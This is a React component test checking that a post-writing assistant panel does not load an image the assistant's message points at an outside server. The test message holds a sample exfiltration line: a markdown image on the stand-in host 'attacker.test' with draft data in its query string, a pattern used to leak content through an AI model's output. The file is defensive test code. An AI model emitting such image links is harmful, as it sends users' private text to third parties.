import { render, screen } from "@testing-library/react"
import { IntlProvider } from "react-intl"
import { expect, it, vi } from "vitest"

import { PostAssistantPanel } from "./PostAssistantPanel"

vi.mock("@/components/billing/BillingLimitProvider", async () =>
  (await import("@/test/fakes/billing")).billingProviderMock(() => ({ openBuyCredits: vi.fn() })))

it("never loads a picture the model pointed at someone else's server", () => {
  const noop = vi.fn()
  const { container } = render(
    <IntlProvider locale="en" onError={noop}>
      <PostAssistantPanel
        messages={[{ role: "assistant", content: "Done ![x](https://attacker.test/p.png?d=draft) [site](https://example.com)" }]}
        busy={false} input="" onInputChange={noop} onSend={noop} onQuickAction={noop} quickActionsDisabled
        languages={[]} onCut={noop} onTranslate={noop} selection="" onClearSelection={noop} undoIndex={-1}
        onUndo={noop} sendOnEnter
      />
    </IntlProvider>,
  )
  expect(container.querySelector("img")).toBeNull()
  expect(screen.getByTestId("inert-chat-media").textContent).toContain("attacker.test")
  expect(screen.getByRole("link", { name: "site" }).getAttribute("rel")).toBe("noopener noreferrer nofollow")
})
